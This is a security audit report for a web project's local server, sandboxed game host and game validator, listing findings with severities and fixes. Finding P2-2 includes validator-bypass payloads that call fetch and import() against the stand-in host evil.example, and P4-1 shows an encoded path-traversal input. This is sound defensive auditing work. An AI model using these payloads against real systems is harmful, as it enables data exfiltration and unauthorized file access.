# Security & Bug Audit — 2026-12-23

Role: Principal Security Auditor & Core Bug Hunter (STRICT READ-ONLY on production code, tests, tools, configs and existing docs).
Target: `E:\mul-yon-project\mul-yon` (read-only audit; the ONLY file created is this document).
Method: multi-phase, file-by-file where feasible, targeted grep sweeps elsewhere; every finding requires exact `file:line`, a concrete failure/attack path, severity, confidence and a read-only proof idea.

> Checkpointing: this document is flushed after EACH phase. If a phase is marked `IN_PROGRESS` or `PENDING`, it is not finished yet.

## Executive Summary (final)

**Findings by severity:** `CRITICAL 0` · `HIGH 0` · `MEDIUM 2` · `LOW 5` · `INFO 3` · `INFO-PRE-LAUNCH 2` (12 total; all are read-only static-analysis results, no production file was modified).

Nothing found is exploitable against the current public GitHub Pages deployment: no DOM XSS sink exists in first-party code, no external runtime URL, no BiDi spoofing characters, no prototype pollution, no committed secret. The two MEDIUM items are sandbox/submission-gate weaknesses that only matter once untrusted community games (Track A) are accepted.

### Top 10 highest-ROI fixes (in order)

**Fast-tier (single file, low risk):**
1. **P2-3** `server.js` — scope `X-Frame-Options: DENY` so same-origin game iframes in `play.html` are not blocked by the local server.
2. **P1-2** `server.js` — always resolve `readJsonBody` on `close` (aborted POST currently leaks a suspended handler).
3. **P4-1** `world-travel.js` — replace the string-prefix world containment with a parsed path/segment check (reject `%2e`/`%2f`).
4. **P2-2** `tools/validate-game.mjs` — promote network APIs to errors and detect `import(`, bare `Function(`, string timers, `insertAdjacentHTML`, protocol-relative URLs, `<base>`/`<meta http-equiv>`.
5. **P2-1** `play.html` + validator — add/enforce a CSP for game frames and correct the "External URLs … are blocked" claim.
6. **P1-1** `server.js` — add a CSP to the local static server (after confirming inline-script usage in `index.html`).
7. **P6-2** `.github/workflows/main.yml` — pin the four official actions to commit SHAs.

**Heavy / Architect-tier (multi-file or design work):**
8. **P2-4** route all non-first-party games through `play.html?game=<id>` and keep direct links only for curated games; define the submission pipeline.
9. **P1-4** before any LAN/Android binding: per-launch bearer token + Origin/Host redesign; keep `write_file` off by default.
10. **P5-1** `three-engine.js` — swap-then-dispose (or reload the previous world on failure) so a failed world load cannot blank the active scene.

### Pre-launch blockers checklist
- [ ] **Android/LAN exposure (P1-4):** server is loopback-only by design (`LOOPBACK_HOSTS`, `server.js:11,66-73`) and the MCP write tool has no per-session auth. Must redesign Host/Origin validation and add authentication before binding non-loopback.
- [ ] **Track A external submissions (P2-1, P2-2, P2-4):** the runtime sandbox is sound against parent/storage access but does not stop network egress, the validator is bypassable, and the launcher currently links games directly (same-origin, unsandboxed). Treat `validate-game.mjs` as advisory only.
- [ ] **Monetization/accounts:** all economy state is client-local (companion ledger is explicitly a practice ledger; shipping quotes are pure client math) and `iris-verifier.js` is a local mock. No client-side balance should be treated as authoritative before a server-side ledger, authentication, and payment integration exist.
- [ ] **Media rights:** default-deny manifests are correctly enforced in pure logic; keep requiring an approved, opt-in rights manifest per locale/adaptation kind.

### Scanned vs. Remaining Files
- **Scanned:** ~30 files read in full (server, sandbox host, validator, router, registry, travel, shipping, companion store/ledger, account store, engine/lifecycle, disposal, input/interaction controllers, shell HTML, CI, package manifest) plus ~20 files read in targeted sections; all 215 `public/src` modules swept for dangerous sinks; 550 `public` text files swept for BiDi controls; 50 `JSON.parse`/storage sites reviewed; repo-wide secrets/PII/absolute-path sweep excluding `node_modules`/`.git`.
- **Remaining (not line-by-line):** the long tail of rendering/expansion/arcade/media/net/vehicle/pillar modules (see "Not Yet Inspected"), `public/worlds/*.json` contents (schema is covered by the world validator and its tests), 127 test files beyond the two read, `public/vendor/**` (third-party), and `docs/**` beyond the ledgers. `public/src/app/renderer-seam.js` does not exist in this tree.

## Progress Tracker

| Phase | Scope | Status | Notes |
| --- | --- | --- | --- |
| 1 | Server, network, paths & deployment surface | DONE | `server.js`, `server-content-types.js`, `public/launcher.html`, `tests/server-security.test.mjs` |
| 2 | Untrusted community code sandbox (`games/play.html`, `tools/validate-game.mjs`) | DONE | `play.html`, `play-host.js`, `validate-game.mjs`, `tests/validate-game.test.mjs`, `hub/games-index.js`, `hub-ui/main.js` (launch path), all 5 games grep-swept + snippets |
| 3 | DOM XSS, injection, BiDi/RTL spoofing, external URL leaks | DONE | Full sink sweep of `public/src` (215 modules), root HTML/CSS, games; targeted reads: `theater-panel.js`, `companion-ui-chat.js`, `companion-ui-dom.js`, `hub-ui/main.js`, `hub-router.js`, `avatar-panel.js`, `ui-panels.js` (newspaper/brand), `texture-preview.html` |
| 4 | Data integrity, schema validation, prototype pollution, realm separation | DONE | `portal-normalizer.js`, `world-travel.js`, `world-registry.js`, `storefront-shipping.js`, `hub-router.js`, `companion.js` (store/import), `companion-proposals.js` (ledger), `account-store.js`, `media-preferences.js`, `companion-accessibility.js`, `hub-ui/storage-safe.js`, `net/protocol.js`; repo-wide `JSON.parse`/storage/`Object.assign` sweeps |
| 5 | Core engine logic bugs, state races, memory/disposal leaks | DONE | `app.js`, `app/world-travel.js`, `app/input-controller.js`, `app/interaction-controller.js`, `app/theater-panel.js`, `app/audio-bridge.js`, `world-renderer.js`, `three/three-engine.js`, `three/disposal.js`, `three/asset-loader.js` (HDR ownership), `three/asset-stream-scheduler.js` (dispose), 3 scene adapters (`dispose`), `renderer/world-scene-builder.js` (disposal), `renderer/lighting-pass.js` + `dynamic-actors.js` (sink check) |
| 6 | Privacy, secrets, tooling & supply-chain hygiene | DONE | Repo-wide secret/PII/local-path sweep (excl. `node_modules`, `.git`); `tools/**` (exec/eval); `package.json`; `public/vendor` inventory; `THIRD_PARTY_LICENSES.md`; `public/assets/PROVENANCE.json`; `.github/workflows/main.yml`; `tools/net-dev/*` |
| 7 | Consolidation, deduplication & prioritized fix plan | DONE | Executive summary below; weak items dropped (see Phase 7 notes) |

## Scanned Files Checklist

Legend: `[x]` inspected (full or targeted read), `[~]` swept by grep only, `[ ]` not yet inspected.

### Phase 1
- [x] `server.js`
- [x] `server-content-types.js`
- [x] `public/launcher.html`
- [x] `tests/server-security.test.mjs` (existing coverage read)

### Phase 2
- [x] `public/games/play.html`
- [x] `public/games/play-host.js`
- [x] `tools/validate-game.mjs`
- [x] `tests/validate-game.test.mjs`
- [x] `public/src/hub/games-index.js`
- [x] `public/src/hub-ui/main.js` (game launch path only)
- [x] all 5 games (`public/games/*`) grep-swept; `court-rally-main.js` / `neon-alley-main.js` storage snippets read

### Phase 3
- [x] `public/**/*.html|js|css` XSS sweep (sink grep over all 215 `public/src` modules + `public/games` + root HTML/CSS)
- [x] BiDi/zero-width control-character scan (550 text files under `public/`)
- [x] External URL/font/CDN sweep across `public/src`, `public/*.css`, `public/games/*`
- [x] Targeted reads: `theater-panel.js`, `companion-ui-chat.js`, `companion-ui-dom.js`, `hub-ui/main.js`, `hub-router.js`, `avatar-panel.js`, `ui-panels.js` (newspaper + brand href), `texture-preview.html`

### Phase 4
- [x] `public/src/three/portal-normalizer.js`
- [x] `public/src/app/world-travel.js`
- [x] `public/src/world-registry.js`
- [x] `public/src/storefront-shipping.js`
- [x] `public/src/hub/hub-router.js`
- [x] `public/src/companion.js` (store parse + memory export/import)
- [x] `public/src/companion-proposals.js` (ledger parse/canonicalization)
- [x] `public/src/account-store.js` (parse/validate)
- [x] `public/src/media-preferences.js`, `public/src/companion-accessibility.js`
- [x] `public/src/hub-ui/storage-safe.js`
- [x] `public/src/net/protocol.js` (decode/validate)
- [~] all other `JSON.parse`/`localStorage` call sites (50 matches) cross-checked by pattern; see Coverage note

### Phase 5
- [x] `public/src/app.js`
- [x] `public/src/app/world-travel.js`
- [x] `public/src/app/input-controller.js`
- [x] `public/src/app/interaction-controller.js`
- [x] `public/src/app/theater-panel.js`
- [x] `public/src/app/audio-bridge.js` (AudioContext lifecycle)
- [x] `public/src/world-renderer.js`
- [x] `public/src/three/three-engine.js`
- [x] `public/src/three/disposal.js`
- [x] `public/src/three/asset-loader.js` (HDR/PMREM ownership)
- [x] `public/src/three/asset-stream-scheduler.js` (dispose path)
- [x] `public/src/three/{brooklyn,ocean,space}-scene-adapter.js` (`dispose()` verified)
- [x] `public/src/renderer/world-scene-builder.js` (GL buffer/texture deletion)
- [x] `public/src/app/ui-panels.js` (menu action wiring / overlays)
- [ ] `public/src/app/renderer-seam.js` — **does not exist in this tree** (verified by grep); nothing to inspect
- [~] `public/src/three/physics-world.js` and other 1000+ line adapters: disposal entry points and contracts checked, not every line

### Phase 6
- [x] Repo-wide secret/key/credential sweep (public, tools, docs, tests, config, .github)
- [x] Email/PII sweep across public, tools, docs, config, tests, .github, markdown
- [x] Local absolute path sweep (`C:\`, `E:\`) outside `node_modules`/`.git`
- [x] `tools/**` for `child_process`/`exec`/`eval`/`Function`
- [x] `package.json`, `public/vendor/**`, `THIRD_PARTY_LICENSES.md`
- [x] `public/assets/**` vs `PROVENANCE.json`
- [x] `.github/workflows/main.yml` permissions/actions
- [x] `tools/net-dev/**` (default bind host)

## Not Yet Inspected

Line-by-line audit was not performed on the following (they were covered only by targeted greps, their tests, or their disposal/lifecycle entry points):

- `public/src/renderer/*` beyond `world-scene-builder.js` (disposal) and `lighting-pass.js`/`dynamic-actors.js` (sink check): `geometry-builders.js`, `gl-utils.js`, `interior-builder.js`, `shaders.js`.
- `public/src/three/**` long tail: most `brooklyn-*.js` (procedural visuals), `ocean-*.js`, `space-*.js`, `physics-world.js` (1064 lines), `procedural-pbr.js`, `asset-stream-cache.js`, `asset-stream-scoring.js`, `asset-stream-adapter.js`.
- `public/src/arcade-*.js`, `companion.js`/`companion-proposals.js` outside the read sections, `companion-ui-*.js` outside chat/dom, `media-*.js` outside their parse functions, `expansion-*`, `hub-ui/grid-viper-host.js`, `net/{room-core,world-sync,ws-client,spatial-aoi,snapshot-buffer}.js`, `vehicles/*`, `biomes/*`, `camera/*`, `diag/*`, `map-provider.js`, `module-registry.js`, `patrol.js`, `procedural-textures.js`, `prop-inspector.js`, `sample-fixtures.js`, `semantic-input.js`, `sparring-ring.js`, `spatial-descriptions.js`, `storefront{,-catalog,-hours}.js`, `street-backdrop.js`, `theater-screen.js`, `ui-menu.js`, `world-interactions.js`, `world-validator.js`, `zone-*.js`.
- `public/src/pillars/**` (education/home-editor/moderation are frozen; spatial-audio checked only via its interface).
- `public/src/expansion-meshes/**`.
- `public/worlds/**/*.json` and `public/media/**/*.json` contents (JSON parse + schema tests apply; not read line-by-line).
- `tests/**` (127 files) beyond `server-security.test.mjs` and `validate-game.test.mjs`.
- `public/vendor/**` (third-party code; licenses verified in `THIRD_PARTY_LICENSES.md`).
- `docs/**` beyond the ledgers and `STATUS.json`/`REPO_MAP` context.
- `public/src/app/renderer-seam.js` — **does not exist** in this checkout.

---

## Phase 7 Notes (consolidation & dropped items)

Re-read of all findings against the anti-noise rules; the following were **dropped** as weak or false positives:

- Windows reserved device names (`/CON`, `/NUL`) in static serving: `fs.lstatSync` on `public/CON` returns `ENOENT` through Node's Win32 path handling, so `serveStatic` cannot open a console device.
- `switchBrooklynEngine` double-trigger race: the menu closes synchronously (`ui-panels.js:678`) before the async toggle, so a second UI trigger cannot arrive; only a test hook could call it concurrently.
- NaN projection aspect when the canvas is zero-sized: self-heals on the next `resizeCanvas()` frame; no persistent failure.
- `parseQuery` (`hub-router.js:107-122`) writing `__proto__`: values are always strings, and assigning a string to `__proto__` is a no-op; no object merge occurs.
- Validator blind spot for binary assets: the runtime sandbox (opaque origin) is the security boundary; covered by P2-1/P2-4 instead.

No finding was duplicated: P1-1 (server CSP) and P2-1 (game-frame CSP) touch the same hardening theme but different surfaces and are cross-referenced.

---

## Phase 1 Findings

### P1-1 — Missing `Content-Security-Policy` on every response
- **File:** `server.js:31` (`SECURITY_HEADERS`), applied at `server.js:37-41` / `server.js:548`
- **Snippet:** `const SECURITY_HEADERS = Object.freeze({ "X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer", "X-Frame-Options": "DENY" });`
- **Failure mode:** A local static server that serves user/community-authored HTML (games, worlds, media notes) with no CSP. Any injected or malicious HTML (e.g. a future community game page, an SVG opened directly, or a DOM-XSS in the app) executes with full same-origin access to the MCP JSON-RPC endpoint. `X-Frame-Options` blocks framing but does not constrain script/connect sources.
- **Severity:** LOW today (loopback only, write tool disabled by default) → MEDIUM if a DOM-XSS exists or `ENABLE_MCP_WRITE=1`.
- **Confidence:** CONFIRMED by code trace.
- **Proof/verification:** `curl -sI http://127.0.0.1:3456/ | Select-String -Pattern "content-security"` returns nothing. Read-only.
- **Fix direction:** Add a CSP for the local server (`default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`) after checking inline-script usage in `index.html`.

### P1-2 — `readJsonBody` leaves the handler suspended forever on an aborted POST
- **File:** `server.js:489-537`, abort path at `server.js:533-535`
- **Snippet:**
  ```js
  req.on("close", () => {
    if (!done && tooLarge) finish({ ok: false, status: 413, error: "Payload too large" });
  });
  ```
- **Failure mode:** If a client disconnects mid-body before the size cap is crossed, no branch resolves the promise (`end` never fires, `error` may not fire on clean abort, `close` only resolves when `tooLarge`). The awaited async request handler stays suspended and retains `chunks` until the process exits. Repeated aborted uploads are a slow memory-retention vector. Also no explicit request timeout beyond Node defaults.
- **Severity:** LOW
- **Confidence:** CONFIRMED by code trace.
- **Proof/verification:** Start server, open a TCP socket, send `POST / HTTP/1.1` + headers + partial body, destroy the socket; the pending promise is retained (observable with `process._getActiveHandles`/heap growth over N repetitions).
- **Fix direction:** In the `close` handler always `finish({ ok: false, status: 400, error: "Bad request" })` when not done, and set `server.requestTimeout`/`headersTimeout` explicitly.

### P1-3 — Top-level request handler swallows every error
- **File:** `server.js:640-651`
- **Snippet:** `} catch { if (!res.headersSent) { ... sendText(res, 500, ...) } else { try { res.destroy(); } catch { /* noop */ } } }`
- **Failure mode:** Programming errors (TypeError from a malformed header/body shape) are indistinguishable from socket errors and are never logged, so real defects stay invisible until they become security-relevant. Not directly exploitable — the 500 path is safe and headers are re-applied.
- **Severity:** INFO
- **Confidence:** CONFIRMED by code trace.
- **Fix direction:** Log the caught error server-side (without echoing it to clients) and keep the generic 500 response.

### P1-4 (PRE-LAUNCH) — Loopback-only trust model will not survive LAN/Android exposure
- **Files:** `server.js:11` (`LOOPBACK_HOSTS`), `server.js:66-73`, `server.js:229-233`, `server.js:96-98`, `server.js:300-340`
- **Snippet:** `const LOOPBACK_HOSTS = new Set(["127.0.0.1", "localhost", "[::1]"]);` … `isMcpWriteEnabled` gated only by `ENABLE_MCP_WRITE === "1"`.
- **Failure mode:** Today this is correct hardening for a local-only server (DNS-rebinding and CSRF are both blocked, proven by `tests/server-security.test.mjs`). The moment the server binds a LAN/Android-reachable interface, the Host/Origin allow-list rejects all legitimate remote clients while offering no authentication for the write tool: any process (or malicious local page once an XSS exists) on the loopback host can write files into the repo root when `ENABLE_MCP_WRITE=1`. There is no per-session auth token.
- **Severity:** INFO-PRE-LAUNCH
- **Confidence:** CONFIRMED (design property), exploitation requires future exposure.
- **Fix direction:** Before any non-loopback binding, add a per-launch bearer token and extend Host/Origin validation to the explicit LAN origin; keep write disabled by default.

---

## Phase 2 Findings

### P2-1 — Sandbox does not block network egress; the page text claims it does
- **Files:** `public/games/play.html:29` (`sandbox="allow-scripts"`), `public/games/play.html:31`
- **Snippet:** `<iframe ... sandbox="allow-scripts" ...>` / `Sandboxed host: game runs in an isolated frame with scripts only. External URLs and parent access are blocked.`
- **Failure mode:** `allow-scripts` without `allow-same-origin` gives an opaque origin (no parent DOM, no storage, no cookies), but it does **not** restrict `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`, `<img>`/navigation to external hosts, or dynamic `import()`. A submitted game can exfiltrate its own frame data (typed input, canvas pixels, generated content) or display phishing UI. Only the greppy validator (P2-2) stands between a submission and this behavior.
- **Severity:** MEDIUM (pre-launch for Track A submissions; current games are first-party and clean)
- **Confidence:** CONFIRMED (platform semantics; no CSP or `connect-src` anywhere in the host).
- **Proof/verification:** A page inside the frame running `fetch("//example.invalid/x")` is only blocked by the absence of a CSP; check with DevTools Network tab. The sandbox attribute list contains no `allow-same-origin`, which is verified statically.
- **Fix direction:** Add a restrictive CSP to the game host (or require and validate a `<meta http-equiv="Content-Security-Policy">` with `default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:` in every accepted game), and correct the note text.

### P2-2 — `validate-game.mjs` is trivially bypassable; network APIs are warnings, not errors
- **Files:** `tools/validate-game.mjs:20-26` (network patterns), `:169-218` (`scanTextForIssues`), `:180-183` (`eval`/`new Function`), `:186-196` (`innerHTML`), `:203-206` (network APIs pushed to `warnings`), `:285` (`ok` is `errors.length === 0`)
- **Snippet:** `while ((m = re.exec(text)) !== null) warnings.push(... network API ${label} ...)` and `return { ok: outErrors.length === 0, ... }`
- **Failure mode:** A game containing the following passes with `ok: true` (verified against the exact regexes): `const f=self["fetch"]; f("//evil.example/x")`, `Function("return 1")()`, `setTimeout("alert(1)",0)`, `el.insertAdjacentHTML("beforeend","x")`, `import("//evil.example/m.js")`, `location.href="//evil.example/y"`. The external-URL scan only matches `http(s)://`, so protocol-relative and `ws(s)://` targets are invisible; `<base>`/`<meta http-equiv="refresh">` are not parsed; network APIs are warnings, so even a literal `fetch("https://…")` does not fail (`ok` stays true, only the URL literal is an error).
- **Severity:** MEDIUM (pre-launch; Track A submission review gate)
- **Confidence:** CONFIRMED (regex-level demonstration, run read-only with the original patterns).
- **Proof/verification:** `node -e` matching the exact regexes against the payload above yields `NO MATCH` for fetch/Function/eval/innerHTML/URL.
- **Fix direction:** Treat network APIs as errors, add `import(`, `Function(` (no `new`), string-argument timers, `insertAdjacentHTML`/`outerHTML`, protocol-relative URLs (`//host`), `<base>` and `<meta http-equiv>`, and document that the validator is advisory while the runtime sandbox is the real boundary.

### P2-3 — `X-Frame-Options: DENY` breaks the sandboxed game host when served by the local server
- **Files:** `server.js:31-35` (global header), `server.js:548` (applied to every response), `public/games/play.html:29` (same-origin iframe)
- **Snippet:** `"X-Frame-Options": "DENY"` … `<iframe id="game-frame" ... src="./neon-alley.html">`
- **Failure mode:** Every static response carries `X-Frame-Options: DENY`, including `/games/*.html`. `play.html?game=<id>` embeds those same-origin pages, so the browser refuses to render the game frame when the app is served by `node server.js`. GitHub Pages (the real deployment) does not send this header, so the bug is invisible there.
- **Severity:** MEDIUM (functional break of the sandbox host in local-server mode)
- **Confidence:** HIGH (code trace; standard browser XFO enforcement) — NEEDS-RUNTIME-REPRO in a browser.
- **Proof/verification:** `curl -sI http://127.0.0.1:3456/games/neon-alley.html` shows `X-Frame-Options: DENY`; open `http://127.0.0.1:3456/games/play.html?game=neon-alley` and the console reports a refused frame.
- **Fix direction:** Scope `X-Frame-Options`/`frame-ancestors` to non-game pages (or use `SAMEORIGIN` on `/games/*`), keeping `DENY` for the app shell.

### P2-4 (PRE-LAUNCH) — Launcher bypasses the sandbox by linking games directly
- **Files:** `public/src/hub-ui/main.js:326-336` (`href: game.entryTarget` / `dataset.href`), `:428-433` (card click navigates to `data-href`), `public/src/hub/games-index.js:8-79`
- **Snippet:** `el("a", { className: "... game-play-btn", href: game.entryTarget, ... })`
- **Failure mode:** `play.html` is not referenced by the launcher at all. Any game added to the catalog (including a future Track A community submission) runs same-origin/unsandboxed with full access to app `localStorage`, the DOM and the local MCP endpoint. Today all five games are first-party, so this is a design gap, not an exploit.
- **Severity:** INFO-PRE-LAUNCH (MEDIUM once untrusted submissions are accepted)
- **Confidence:** CONFIRMED by code trace.
- **Fix direction:** Route any non-first-party game through `play.html?game=<id>` and keep direct links only for curated first-party games.

---

## Phase 3 Result

No reportable XSS/injection finding. Evidence (all read-only):

- **Zero HTML sinks:** a repo-wide grep of `public/src` for `innerHTML|outerHTML|insertAdjacentHTML|document.write|eval(|new Function|Function(|setTimeout("…")|srcdoc|javascript:` returns only code comments asserting "zero innerHTML" (e.g. `public/src/three/asset-loader.js:3`). The only `createElementNS` call sites use fixed SVG tags; `avatar-panel.js:323` additionally allowlists `layer.tag` through `SVG_TAGS` before creating nodes.
- **Safe text paths verified by reading:** `theater-panel.js:236,247,249,319-320` (captions/title/status/disclosure), `companion-ui-chat.js:31-33,47,60,105,136,143,151,156` (roster, captions, messages), `ui-panels.js:1048-1063` (newspaper), `hub-ui/main.js:53-71` (`el()` uses `textContent`/`setAttribute`).
- **No dynamic dangerous attributes:** only computed `href`s are `ui-panels.js:1083` (static brand href + allow-listed `perf`/`renderer` params, `hub-router.js:26-27,29-64`) and `hub-ui/main.js:374,434` (frozen catalog entries).
- **BiDi spoofing:** scan of all text files under `public/` for U+202A–U+202E, U+2066–U+2069, U+200E/U+200F, U+061C → **0 hits** (550 files).
- **External URL leaks:** `public/src` has zero `http(s)://` strings except W3C SVG namespaces and the `document.baseURI`/`localhost` fallbacks. Root CSS and game CSS contain no `@import`, `url(...)` or `@font-face`. `index.html` import map resolves `three`, `cannon-es` locally. No `target="_blank"` anywhere in first-party code.
- **Root HTML:** `index.html`, `launcher.html`, `play.html` and the 5 games contain no inline event handlers; only `texture-preview.html:126` has an inline module script, which builds DOM from canvas data with `createElement`/`textContent`.

---

## Phase 4 Findings

### P4-1 (LOW, defense-in-depth) — World URL containment uses a string prefix, not a parsed path check
- **Files:** `public/src/app/world-travel.js:54-57` (`worldUrl`), `:114-120` (`resolveWorldUrl`), `public/src/three/portal-normalizer.js:256-336` (`resolveTravelTarget`)
- **Snippet:**
  ```js
  const target = worldUrl(resolveWorldReference(reference));
  if (!target.href.startsWith(worldRootUrl().href)) throw new Error("World references must stay inside the worlds directory.");
  ```
- **Failure mode:** `worldUrl()` normalizes only leading slashes and a `worlds/` prefix; containment is a raw string prefix test. An encoded traversal such as `..%2f..%2fpackage.json` resolves to `<root>/worlds/..%2f..%2fpackage.json`, which passes `startsWith("<root>/worlds/")` and is sent to the static host. Both current hosts stop it (local `server.js` decodes and rejects `..` segments at `server.js:382-410`; GitHub Pages does not decode `%2f` into path separators), so no file outside `worlds/` is confirmed readable today. It is a bypass of the client-side check that depends entirely on host normalization semantics. Reachable only when the registry index failed to load (`worlds.length === 0`), where `resolveTravelTarget` returns a raw `.json` path as `ok`.
- **Severity:** LOW
- **Confidence:** HIGH (code trace); NEEDS-RUNTIME-REPRO for any static host that decodes `%2f` before normalization.
- **Proof/verification:** `new URL("..%2f..%2fpackage.json", "http://h/worlds/").href` → `http://h/worlds/..%2f..%2fpackage.json` (passes the prefix check). Then `curl "http://127.0.0.1:3456/worlds/..%2f..%2fpackage.json"` returns 403.
- **Fix direction:** Resolve and compare `new URL(target).pathname` segment-wise against the `/worlds/` prefix (and reject `%2e`/`%2f` segments), not the raw href string.

### Phase 4 Result
No prototype pollution, no unvalidated storage-boot path, no realm-gate bypass found:
- `world-registry.js` enforces key allowlists, bounded tuples, safe relative paths (`..`/backslash/control chars rejected), realm/manifest consistency and cross-realm portal declaration.
- `portal-normalizer.js` re-checks the expansion allowlist; `world-travel.js:446-450` re-checks the fetched document's `environment` before loading, and `:441` enforces `target.origin === window.location.origin`.
- `companion.js:598-644` and `companion-proposals.js:518-531` validate every field of persisted state and return defaults on failure; import is size-capped (`companion.js:819`) and schema-checked.
- `Object.assign` is only used to attach function tables (`app.js:180`, `companion-ui*.js`); `net/protocol.js:21` explicitly rejects `__proto__`/`constructor`/`prototype` keys. No merge of parsed data into prototypes.
- `parseQuery` (`hub-router.js:107-122`) assigns strings into a fresh object only (`__proto__` assignment with a string is a no-op); route params are allow-listed (`world` against `KNOWN_WORLD_IDS`, `tab` by regex).

---

## Phase 5 Findings

### P5-1 — A failed Three.js world load destroys the currently active scene
- **Files:** `public/src/three/three-engine.js:202-238` (`loadWorld`), specifically `unloadScene()` at `:206` vs the throw at `:237`; recovery gap in `public/src/app/world-travel.js:557-560` and `:632-649`
- **Snippet:**
  ```js
  function loadWorld(data, options = {}) {
    if (!supported || !renderer) throw ...
    unloadScene();                    // disposes the active adapter
    ...
    } else {
      unloadScene();
      throw new Error(`Unsupported Three.js environment: ...`);
    }
  ```
- **Failure mode:** `unloadScene()` disposes the active adapter before the next adapter is constructed. If construction throws (unsupported/malformed world document, adapter init error), the engine is left with `activeAdapter === null`. `world-travel.js` catches the error and restores `state.world`/`state.activeEngine` to the previous values, but the previous GPU scene is already gone, so the player sees a blank canvas while the app believes the old world is active. Same ordering risk applies to any adapter constructor that throws mid-way.
- **Severity:** LOW (UX/robustness, no data loss; recoverable by traveling again)
- **Confidence:** HIGH by code trace; NEEDS-RUNTIME-REPRO in a browser with a malformed world JSON.
- **Proof/verification:** `window.__MULYON_STAGE2B__.travelTo("real-world/space/does-not-exist.json")` while in a Three.js world: the fetch failure path restores state while the canvas stays blank. Alternatively stub an adapter throw.
- **Fix direction:** Build and validate the next adapter first, and only then dispose the previous one (swap-then-dispose), or re-load the previous world in the catch path.

### Phase 5 Result (leak/lifecycle review)
- Three.js adapters contain **no** `setTimeout`/`setInterval`/`requestAnimationFrame`/`addEventListener` (grep: zero matches outside `three-engine.js`), so there are no stale callbacks mutating disposed state.
- `three-engine.js:401-429` removes media-query listeners, disconnects the `ResizeObserver`, disposes the renderer and removes its canvas; `dispose()` is also wired to `pagehide` (`app.js:379-384`).
- `disposal.js` dedupes by object identity and covers material texture keys, shader uniform textures, shadow maps, skeletons, `InstancedMesh`, scene background/environment and explicit PMREM/render-target disposables.
- `asset-loader.js:256-279` protects cached HDR render targets from a single scene teardown; `brooklyn-scene-adapter.js:658-673` disposes local models, local PBR textures, physics bodies, the asset loader, the sky env target and the scene, then clears caches.
- `world-scene-builder.js:467-500` deletes every WebGL 1 buffer/texture when replacing a world.
- `audio-bridge.js:313-340` stops oscillators and closes the `AudioContext` on dispose.
- `app.js` clamps frame delta to 50 ms, pauses the heavy 3D step under full-cover overlays and hidden tabs, and guards portal travel with `transitioning`.

---

## Phase 6 Findings

### P6-1 (INFO) — Archived handoff doc leaks a developer machine path
- **File:** `docs/archive/DETOX_HANDOFF.md:3,9-12,19-21`
- **Snippet:** ``Consolidation pass on `E:\mul-yon-project\mul-yon` …`` / `E:/mul-yon-project/...`
- **Failure mode:** Public repository docs disclose a contributor's local directory layout. No credentials, no runtime exposure (docs are not shipped to Pages; the workflow uploads only `public`). Minor privacy/OSINT item.
- **Severity:** INFO
- **Confidence:** CONFIRMED
- **Fix direction:** Replace absolute paths with repo-relative paths in the archived doc if path privacy matters.

### P6-2 (INFO) — GitHub Actions pinned by major tag rather than commit SHA
- **File:** `.github/workflows/main.yml:25-34`
- **Snippet:** `uses: actions/checkout@v4` … `actions/deploy-pages@v4`
- **Failure mode:** A compromised or retagged action could execute in the Pages deploy job. Permissions are already minimal (`contents: read`, `pages: write`, `id-token: write`) and only `public/` is uploaded, so impact is bounded to the deployment.
- **Severity:** INFO
- **Confidence:** CONFIRMED (configuration fact)
- **Fix direction:** Pin the four official actions to full commit SHAs (Dependabot can keep them updated).

### Phase 6 Result
- **Zero secrets/credentials** in first-party files: no private keys, cloud keys, tokens or passwords; matches are only PII-field denylists (`underwater-scene.js:28`, `space-scene.js:29`, `shops-catalog.js:13`, `commerce-adapter.js:8`, `media-index.js:10`) and credential-rejection regexes (`map-provider.js:33,295-297`).
- **Zero real PII:** the only email-shaped strings are test fixtures (`a@b.com`, `x@y.com`, `a@b.example`) and the required `ws` maintainer attribution in `THIRD_PARTY_LICENSES.md:164`.
- **Zero local absolute paths in shipped runtime code** (`public/`); they appear only in the archived doc above and two test fixtures.
- **Tooling:** no `child_process`, `exec`, `eval` or `new Function` in `tools/**` (only `RegExp.exec` loops); `tools/net-dev/relay-server.mjs:8` defaults to `127.0.0.1` with origin allow-listing and rate limits.
- **Supply chain:** runtime vendor is only `three` + `cannon-es` (both MIT, licensed with verbatim notices); `ws` is a devDependency only; `PROVENANCE.json` lists all 22 real assets with no missing/unlisted files (only `.gitkeep` placeholders are unlisted); CI has minimal permissions and deploys only `public/`.






